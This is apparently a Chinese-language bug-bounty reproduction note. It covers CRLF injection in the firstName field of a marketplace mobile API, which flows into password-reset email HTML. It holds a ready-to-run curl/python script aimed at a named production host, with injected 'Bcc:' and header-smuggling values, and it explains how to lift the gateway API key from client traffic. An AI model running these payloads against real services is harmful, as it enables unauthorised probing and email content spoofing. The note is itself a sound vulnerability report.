# PUT /app/api/v1/profile：firstName 接受裸 CRLF/LF 并原样进入密码重置邮件 HTML 正文

> 同产品已有一条 kb#1266（同一 PUT /v1/profile 的 **dateOfBirth** 只做正则校验、缺日历语义）。
> 本条是**不同字段、不同 sink**：firstName → 事务邮件正文，机理与危害均不同，不重复。

## 一、前置条件
- `BASE = https://marketplace-api.oneplace-platform.com`（移动端 REST，路径前缀 `/app/api/v1`）。
- 网关 `X-API-Key`（App 内置常量，从客户端内存/流量或 OpenAPI 侧现取，随构建轮换，**勿抄死值**；取法见 kb#1059）。
- 任一自助注册账号的 `Authorization: Bearer <accessToken>`（注册免费，邮箱 OTP 自动投递）。
- 一个自己能读信的收件箱（mail.tm / 临时邮箱），用于触发并取回原始 MIME。
- **必须直连**：`curl --noproxy '*'`。走本机 mitm 代理会被改写成 403/代理页，这是本目标第一假阴性来源。
- `Content-Type: application/json`；Jackson 严格 DTO，包内出现未知字段会整包 400。

## 二、四步复现
```bash
TARGET='https://marketplace-api.oneplace-platform.com'
KEY='<X-API-Key>'
EMAIL='<自有账号邮箱>'; PASS='<自有口令>'
H_JSON=(-H "X-API-Key: $KEY" -H 'Content-Type: application/json')

# 0) 登录取 Bearer
AT=$(curl -sS --noproxy '*' -X POST "$TARGET/app/api/v1/auth/login" "${H_JSON[@]}" \
  -d "{\"email\":\"$EMAIL\",\"password\":\"$PASS\",\"deviceInfo\":\"artex-probe\",\"appVersion\":\"1.3.0\"}" \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["accessToken"])')
H_AUTH=(-H "X-API-Key: $KEY" -H "Authorization: Bearer $AT" -H 'Content-Type: application/json')

# 1) 注入 CRLF（用 python 生成体，避免 shell 吞掉 \r）
python3 - <<'PY' > /tmp/body_crlf.json
import json
print(json.dumps({"firstName": "P61\r\nBcc: probe1794284004ilysl@fldubai.com"}))
PY
curl -sS --noproxy '*' -X PUT "$TARGET/app/api/v1/profile" "${H_AUTH[@]}" \
  --data-binary @/tmp/body_crlf.json -w '\n%{http_code} %{size_download}\n'
#   期望 200：{"reason":"PROFILE_UPDATED","success":true,"data":{"firstName":"P61\r\nBcc: ...",...}}

# 2) 纯 LF 变体（确认不是只放过 CRLF 的偶发）
curl -sS --noproxy '*' -X PUT "$TARGET/app/api/v1/profile" "${H_AUTH[@]}" \
  -H 'Content-Type: application/json' \
  --data-binary '{"firstName":"P61\nX-Inject: 1"}' -w '\n%{http_code} %{size_download}\n'
#   期望 200

# 3) 长度门对照（证明唯一约束是 ≤64 字符）
python3 -c 'import json;print(json.dumps({"firstName":"A"*65}))' > /tmp/body65.json
curl -sS --noproxy '*' -X PUT "$TARGET/app/api/v1/profile" "${H_AUTH[@]}" \
  --data-binary @/tmp/body65.json -w '\n%{http_code} %{size_download}\n'
#   期望 400 / 233B {"code":"400","data":{"firstName":"First name must not exceed 64 characters"}}

# 4) 触发密码重置邮件（发到自己的收件箱）
curl -sS --noproxy '*' -X POST "$TARGET/app/api/v1/auth/request-password-reset" "${H_JSON[@]}" \
  -d '{"verificationMethod":"EMAIL","email":"<自己的收件邮箱>","deviceInfo":"artex-tpl-probe"}' \
  -w '\n%{http_code} %{size_download}\n'
#   期望 200 {"reason":"PASSWORD_RESET_CODE_SENT"}
#   取原始 MIME：GET https://api.mail.tm/messages/<id>/download
#   看到 HTML 正文：<span class="user-name">P61
#   X-Inject: 1</span>      ← CRLF 原样保留
```

## 三、判据（三条一起看，缺一会误判）
| 检查 | 结论 |
|---|---|
| PUT 200 且 `data.firstName` 原样含 `\r\n` / `\n` | 控制字符被接受并持久化（写面校验缺失成立） |
| 65+ 字符 → 400「First name must not exceed 64 characters」 | 唯一约束是长度，不是字符集白名单 |
| 邮件 HTML 正文 `<span class="user-name">` 内原样出现换行 | 用户可控字段流入出站邮件正文（输出编码缺失） |
| 原始 MIME 的 `To/Cc/Bcc` 未变、无 `X-Inject`/新增 Bcc 头 | **不构成** SMTP 头注入（不要升级） |
| firstName=`<%=7*7%>` 在正文被转义为 `&lt;%=7*7%&gt;` | **不构成** SSTI（不要升级） |

## 四、失败时的常见原因
- **403 / 代理页 HTML**：没加 `--noproxy '*'` → 加上；或换成 `requests trust_env=False`。
- **401「Access token is required」（约 174B）**：只带了 X-API-Key、漏了 Bearer。
- **401/403 网关层**：X-API-Key 过期或被轮换 → 从客户端内存/流量现取。
- **400「Malformed JSON request, Parsing error」**：包内带了 `accountId`/`role`/`emailVerified`/`balance` 等未知字段，Jackson 白名单整包拒绝 —— 是 DTO 生效，不是校验缺失。
- **PUT 200 但邮件正文没换行**：可能只回显未落库或被转义；先 GET `/app/api/v1/profile` 回读 `firstName` 确认值真持久化，再检查是否读的是纯文本 part（应看 `text/html` part 与原始 MIME）。
- **收不到邮件**：重置码窗口约 20 分钟；mail.tm 轮询间隔 ≥3s；确认 `verificationMethod`/`email`/`deviceInfo` 三字段齐全。
- **把 CRLF 直接写进 bash 单引号**：`\r\n` 不会展开，必须用 python/json 生成 body 或 `$'...'`。

## 五、危害边界（如实标注，定 low）
- **已证**：资料字段可持久化任意 CRLF/LF，并在官方事务邮件 HTML 正文中原样渲染；可用于正文视觉伪造、换行注入日志/邮件正文。
- **未证/已证否**：未穿透 SMTP 头（原始 MIME 头字段无变化）；未做模板求值（模板表达式被 HTML 转义）。**不要**对外表述为「邮件头注入」或「SSTI」。
- 影响面限于账号自身资料字段与其触发的邮件正文；无横向读写他人数据的能力。
- 测完把 `firstName` 复位为正常值，避免污染账号与后续并行测试。